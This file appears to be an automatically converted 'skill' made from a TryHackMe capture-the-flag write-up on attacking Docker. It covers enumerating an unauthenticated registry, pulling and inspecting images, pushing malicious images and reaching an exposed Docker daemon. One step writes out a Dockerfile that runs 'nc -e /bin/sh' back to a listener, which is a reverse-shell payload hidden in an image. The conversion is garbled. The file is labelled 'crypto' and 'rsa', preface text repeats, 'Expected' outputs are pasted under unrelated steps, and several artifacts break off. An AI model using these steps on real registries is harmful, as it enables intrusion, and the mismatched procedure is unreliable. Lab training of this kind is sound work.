---
id: challenge-the-docker-rodeo-6ab24c
name: The Docker Rodeo
description: The prerequisites for this room are a bit more complicated then most rooms, however, I'll detail every step of the way. 1.1. Getting Setup 1.1.1. I strongly recommend using the TryHackMe AttackBox for this room for the most reliable experience. 1.1.2. Deploy the Instance attached to this room and wait for the IP address to be displayed. Take note of the IP address for your deployed Instance: MACHINE_IP 1.2. Add your Instance IP address to /etc/hosts Once you have been given your IP address, you will need to create an entry in your /etc/hosts file with both the IP address and docker-rodeo.thm 1
category: crypto
triggers: [the docker rodeo, rsa, unknown, docker, rodeo]
tools: [nmap, curl, wget, netcat, python, file, openssl, git, docker]
artifacts: [.json]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-35bc647f86d4
source_type: challenge
version: 1.0.0
level: technique
depends_on: [crypto-category-overview]
references: [skill:crypto-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# The Docker Rodeo

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-35bc647f86d4.json` (`TECH-5030079FE4B69334`)
**Source validation:** `imported`

## When to use

- The Docker Rodeo
- rsa
- Unknown

## Steps

### 1. 1. Preface: Setting up Docker for this Room (Deploy #1)

The prerequisites for this room are a bit more complicated then most rooms, however, I'll detail every step of the way. 1.1. Getting Setup 1.1.1. I strongly recommend using the TryHackMe AttackBox for this room for the most reliable experience. 1.1.2. Deploy the Instance attached to this room and wait for the IP address to be displayed. Take note of the IP address for your deployed Instance: MACHINE_IP 1.2. Add your Instance IP address to /etc/hosts Once you have been given your IP address, you Documented artifact: { "insecure-registries" : ["docker-rodeo.thm:5000","docker-rodeo.thm:7000"] }

**Expected:** 1.4.1. sudo systemctl stop docker 1.4.2. Wait for approximately 30 seconds 1.4.3. sudo systemctl start docker

### 2. 1. Preface: Setting up Docker for this Room (Deploy #1) (command 2)

The prerequisites for this room are a bit more complicated then most rooms, however, I'll detail every step of the way. 1.1. Getting Setup 1.1.1. I strongly recommend using the TryHackMe AttackBox for this room for the most reliable experience. 1.1.2. Deploy the Instance attached to this room and wait for the IP address to be displayed. Take note of the IP address for your deployed Instance: MACHINE_IP 1.2. Add your Instance IP address to /etc/hosts Once you have been given your IP address, you Documented artifact: ┌──(kali㉿kali)-[/etc/docker] └─$ cat /etc/hosts {target_ip} webenum.thm {target_ip} mysubdomain.webenum.thm {target_ip} learning.webenum.thm {target_ip} products.webenum.thm {target_ip} Products.webenum.thm {target_ip} wpscan.thm {target_ip} blog.thm {target_ip} erit.thm {target_ip} docker-rodeo.thm ┌──(kali㉿kali)-[~] └─$ cd /etc/docker ┌──(kali㉿kali)-[/etc/docker] └─$ ls key.json ┌──(root㉿kali)-[/etc/docker] └─# nano daemon.json ┌──(root㉿kali)-[/etc/docker] └─# cat daemon.j

**Expected:** 1.4.1. sudo systemctl stop docker 1.4.2. Wait for approximately 30 seconds 1.4.3. sudo systemctl start docker

### 3. 3.1. What is a Docker Registry?

Before we begin exploiting a Docker Registry, we need to first understand not only how we interact with them, but as to why they are so lucrative for us pentesters. If you're familiar with Git and services such as GitHub and Gitlab, this'll be a breeze. However, let's explain a bit further to ensure we're all on the same page. Docker Registries, at their fundamental, are used to store and provide published Docker images for use. Using repositories, creators of Docker images can switch between mu

```bash
docker pull rustscan/rustscan:1.8.0

 docker pull rustscan/rustscan:latest

┌──(kali㉿kali)-[~]
└─$ sudo docker pull rustscan/rustscan:latest
[sudo] password for kali:
latest: Pulling from rustscan/rustscan
339de151aab4: Pull complete
b393a686621b: Pull complete
3cf8a394b878: Pull complete
Digest: sha256:8ec1f92163e51259b9da5d7ebddb7973074cf7a014447547417e5ff278e24bec
Status: Downloaded newer image for rustscan/rustscan:latest
docker.io/rustscan/rustscan:latest

I've learnt about Docker registries
```

**Expected:** ┌──(kali㉿kali)-[~] └─$ rustscan --version rustscan 2.0.0 ┌──(kali㉿kali)-[~] └─$ nmap --version Nmap version 7.92 ( https://nmap.org ) Platform: x86_64-pc-linux-gnu Compiled with: liblua-5.3.6 openssl-3.0.5 libssh2-1.10.0 libz-1.2.11 libpcre-8.39 nmap-libpcap-1.7.3 nmap-libdnet-1.12 ipv6 Compiled without: Available nsock engines: epoll poll select ──(kali㉿kali)-[~] └─$ sudo apt install nmap Reading package lists... Done Building dependency tree... Done Reading state information... Done The follow

### 4. 3.2. Interacting with a Docker Registry

As with any system that we are going to be penetration testing, we need to enumerate the services running to understand any potential entry points. In our case, Docker Registry runs on port 5000 by default, however, this can be easily changed, so it is worth confirming via with a nmap scan like so: Not only is Nmap capable of discovering the Docker Registry, but also the API version - this is important to note for how we will interact with it. JavaScript Object Notation is an open standard file Documented artifact: getting tags GET http://docker-rodeo.thm:5000/v2/cmnatic/myapp1/tags/list { "name": "cmnatic/myapp1", "tags": [ "notsecure", "latest", "secured" ] }

**Expected:** ┌──(kali㉿kali)-[~] └─$ sudo nmap -sV {target_ip} Starting Nmap 7.93 ( https://nmap.org ) at 2022-10-25 11:37 EDT Nmap scan report for docker-rodeo.thm ({target_ip}) Host is up (0.33s latency). Not shown: 997 closed tcp ports (reset) PORT STATE SERVICE VERSION 22/tcp open ssh OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0) 5000/tcp open http Docker Registry (API: 2.0) 7000/tcp open http Docker Registry (API: 2.0) Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel Service detecti

### 5. 3.2. Interacting with a Docker Registry (command 2)

As with any system that we are going to be penetration testing, we need to enumerate the services running to understand any potential entry points. In our case, Docker Registry runs on port 5000 by default, however, this can be easily changed, so it is worth confirming via with a nmap scan like so: Not only is Nmap capable of discovering the Docker Registry, but also the API version - this is important to note for how we will interact with it. JavaScript Object Notation is an open standard file Documented artifact: GET ttp://docker-rodeo.thm:5000/v2/cmnatic/myapp1/manifests/notsecure { "schemaVersion": 1, "name": "cmnatic/myapp1", "tag": "notsecure", "architecture": "amd64", "fsLayers": [ { "blobSum": "sha256:6e9b6055dfc50d2c85f1d56a61686f0f155632ed00eb484f2faae99fcdde9bee" }, { "blobSum": "sha256:a3ed95caeb02ffe68cdd9fd84406680ae93d633cb16422d00e8a7c22955b46d4" }, { "blobSum": "sha256:4429b8d1a27b563a13bea19a39dc9cda477b77bb94dcf95236b80bfaeaddd4b9" } ], "history": [ { "v1Compatibilit

**Expected:** ┌──(kali㉿kali)-[~] └─$ sudo nmap -sV {target_ip} Starting Nmap 7.93 ( https://nmap.org ) at 2022-10-25 11:37 EDT Nmap scan report for docker-rodeo.thm ({target_ip}) Host is up (0.33s latency). Not shown: 997 closed tcp ports (reset) PORT STATE SERVICE VERSION 22/tcp open ssh OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0) 5000/tcp open http Docker Registry (API: 2.0) 7000/tcp open http Docker Registry (API: 2.0) Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel Service detecti

### 6. 3.2. Interacting with a Docker Registry (command 3)

As with any system that we are going to be penetration testing, we need to enumerate the services running to understand any potential entry points. In our case, Docker Registry runs on port 5000 by default, however, this can be easily changed, so it is worth confirming via with a nmap scan like so: Not only is Nmap capable of discovering the Docker Registry, but also the API version - this is important to note for how we will interact with it. JavaScript Object Notation is an open standard file Documented artifact: Getting repositories GET http://docker-rodeo.thm:7000/v2/_catalog { "repositories": [ "securesolutions/webserver" ] } Getting tags GET http://docker-rodeo.thm:7000/v2/securesolutions/webserver/tags/list { "name": "securesolutions/webserver", "tags": [ "production" ] } Getting manifest file GET http://docker-rodeo.thm:7000/v2/securesolutions/webserver/manifests/production { "schemaVersion": 1, "name": "securesolutions/webserver", "tag": "production", "architecture": "amd64", 

**Expected:** ┌──(kali㉿kali)-[~] └─$ sudo nmap -sV {target_ip} Starting Nmap 7.93 ( https://nmap.org ) at 2022-10-25 11:37 EDT Nmap scan report for docker-rodeo.thm ({target_ip}) Host is up (0.33s latency). Not shown: 997 closed tcp ports (reset) PORT STATE SERVICE VERSION 22/tcp open ssh OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0) 5000/tcp open http Docker Registry (API: 2.0) 7000/tcp open http Docker Registry (API: 2.0) Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel Service detecti

### 7. 4. Vulnerability #2: Reverse Engineering Docker Images

We'll be following on from the previous vulnerability outlined in Task 3. "Abusing a Docker Registry". As we've discovered, we are able to query the Docker registry and the data contained within without needing to authenticate. Not only can we query Docker registries, but a fundamental feature of Docker is being able to download these repositories for someone to use themselves. This is known as an image; tools such as Dive to reverse engineer these images that we download. Without doing it justi Documented artifact: ┌──(kali㉿kali)-[~] └─$ sudo docker pull docker-rodeo.thm:5000/dive/example Using default tag: latest latest: Pulling from dive/example bb79b6b2107f: Pull complete 563c5c58c7e4: Pull complete d0bfbff8c909: Pull complete cadf54e21bb7: Pull complete 4b40ce202545: Pull complete 8344f1c4be8e: Pull complete 6beebab80685: Pull complete Digest: sha256:7293ed88421ff1823a51d4d80eb98d5b55a1fdeda5ae91b043a9cdf621ed8184 Status: Downloaded newer image for docker-rodeo.thm:5000/dive/examp

### 8. 4. Vulnerability #2: Reverse Engineering Docker Images (command 2)

We'll be following on from the previous vulnerability outlined in Task 3. "Abusing a Docker Registry". As we've discovered, we are able to query the Docker registry and the data contained within without needing to authenticate. Not only can we query Docker registries, but a fundamental feature of Docker is being able to download these repositories for someone to use themselves. This is known as an image; tools such as Dive to reverse engineer these images that we download. Without doing it justi Documented artifact: ┌──(kali㉿kali)-[~] └─$ sudo docker images REPOSITORY TAG IMAGE ID CREATED SIZE blockchain-demo latest aa0a2a620e24 2 months ago 183MB node alpine 16b18c065537 2 months ago 166MB rustscan/rustscan latest 32635bbf7b6c 15 months ago 41.7MB docker-rodeo.thm:5000/dive/example latest 398736241322 2 years ago 87.1MB

### 9. 4. Vulnerability #2: Reverse Engineering Docker Images (command 3)

We'll be following on from the previous vulnerability outlined in Task 3. "Abusing a Docker Registry". As we've discovered, we are able to query the Docker registry and the data contained within without needing to authenticate. Not only can we query Docker registries, but a fundamental feature of Docker is being able to download these repositories for someone to use themselves. This is known as an image; tools such as Dive to reverse engineer these images that we download. Without doing it justi Documented artifact: installing dive ──(kali㉿kali)-[~] └─$ wget https://github.com/wagoodman/dive/releases/download/v0.9.2/dive_0.9.2_linux_amd64.deb sudo apt install ./dive_0.9.2_linux_amd64.deb ──(kali㉿kali)-[~] └─$ dive 398736241322 Image Source: docker://398736241322 Fetching image... (this can take a while for large images) Handler not available locally. Trying to pull '398736241322'... Using default tag: latest Got permission denied while trying to connect to the Docker daemon socket at u

### 10. 5. Vulnerability #3: Uploading Malicious Docker Images

Continuing with exploiting the vulnerable Docker Registry from Task 3. "Abusing a Docker Registry", we can upload (or push) our own images to a repository, containing malicious code. Repositories can have as little or as many tags as the owners wish. However, every repository is guaranteed to have a "latest" tag. This tag is a copy of the latest upload of an image. When a docker pull or docker run command is issued, Docker will first try to find a copy of the image (i.e. cmnatic/myapp1) on the h Documented artifact: ┌──(kali㉿kali)-[~/docker_rodeo] └─$ cat Dockerfile FROM debian:jessie-slim RUN apt-get update -y RUN apt-get install netcat -y RUN nc -e /bin/sh {target_ip} 1337 ┌──(kali㉿kali)-[~/docker_rodeo] └─$ sudo docker build . Sending build context to Docker daemon 2.048kB Step 1/4 : FROM debian:jessie-slim jessie-slim: Pulling from library/debian 3cf890347392: Pull complete Digest: sha256:b9b0e7354098cbd534861d7532c082fb81cdb4d893303ba1f322f52c9e583cd2 Status: Downloaded newer imag

### 11. 6. Vulnerability #4: RCE via Exposed Docker Daemon

6.1. Unix Sockets 101 (no travel adapter required) If I were to mention the word "socket" you would most likely think of networking, right? Well, you're not wrong in doing so. With that said, what is often seldom discussed is UNIX sockets...Put simply, a UNIX socket accomplishes the same job as it's networking sibling - moving data, albeit all within the host itself by using the filesystem rather than networking interfaces/adapters; Interprocess Communication (IPC) is an essential part to an ope Documented artifact: ┌──(kali㉿kali)-[~/docker_rodeo] └─$ sudo docker ps -a CONTAINER ID IMAGE COMMAND CREATED STATUS PORTS NAMES b154d1c7b280 blockchain-demo:latest "docker-entrypoint.s…" 2 months ago Exited (137) 2 months ago blockchain-demo-master_blockchain-demo_1 ┌──(kali㉿kali)-[~/docker_rodeo] └─$ sudo docker -H tcp://{target_ip}:2375 ps CONTAINER ID IMAGE COMMAND CREATED STATUS PORTS NAMES 63b932f4d7d2 privileged-container "/usr/sbin/sshd -D" 23 months ago Up 10 minutes 0.0.0.0:2244->22/t

**Expected:** ┌──(kali㉿kali)-[/etc/docker] └─$ rustscan -a {target_ip} --ulimit 5500 -b 65535 -- -A .----. .-. .-. .----..---. .----. .---. .--. .-. .-. | {} }| { } |{ {__ {_ _}{ {__ / ___} / {} \ | `| | | .-. \| {_} |.-._} } | | .-._} }\ }/ /\ \| |\ | `-' `-'`-----'`----' `-' `----' `---' `-' `-'`-' `-' The Modern Day Port Scanner. ________________________________________ : https://discord.gg/GFrQsGy : : https://github.com/RustScan/RustScan : -------------------------------------- Nmap? More like slowmap.🐢 [

### 12. 6. Vulnerability #4: RCE via Exposed Docker Daemon (command 2)

6.1. Unix Sockets 101 (no travel adapter required) If I were to mention the word "socket" you would most likely think of networking, right? Well, you're not wrong in doing so. With that said, what is often seldom discussed is UNIX sockets...Put simply, a UNIX socket accomplishes the same job as it's networking sibling - moving data, albeit all within the host itself by using the filesystem rather than networking interfaces/adapters; Interprocess Communication (IPC) is an essential part to an ope Documented artifact: ┌──(kali㉿kali)-[~/docker_rodeo] └─$ sudo systemctl stop docker Warning: Stopping docker.service, but it can still be activated by: docker.socket ┌──(kali㉿kali)-[~/docker_rodeo] └─$ sudo docker stop b154d1c7b280 b154d1c7b280 ┌──(kali㉿kali)-[~/docker_rodeo] └─$ sudo docker ps -a CONTAINER ID IMAGE COMMAND CREATED STATUS PORTS NAMES b154d1c7b280 blockchain-demo:latest "docker-entrypoint.s…" 2 months ago Exited (137) 2 months ago blockchain-demo-master_blockchain-demo_1 ┌──(kal

**Expected:** ┌──(kali㉿kali)-[/etc/docker] └─$ rustscan -a {target_ip} --ulimit 5500 -b 65535 -- -A .----. .-. .-. .----..---. .----. .---. .--. .-. .-. | {} }| { } |{ {__ {_ _}{ {__ / ___} / {} \ | `| | | .-. \| {_} |.-._} } | | .-._} }\ }/ /\ \| |\ | `-' `-'`-----'`----' `-' `----' `---' `-' `-'`-' `-' The Modern Day Port Scanner. ________________________________________ : https://discord.gg/GFrQsGy : : https://github.com/RustScan/RustScan : -------------------------------------- Nmap? More like slowmap.🐢 [

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
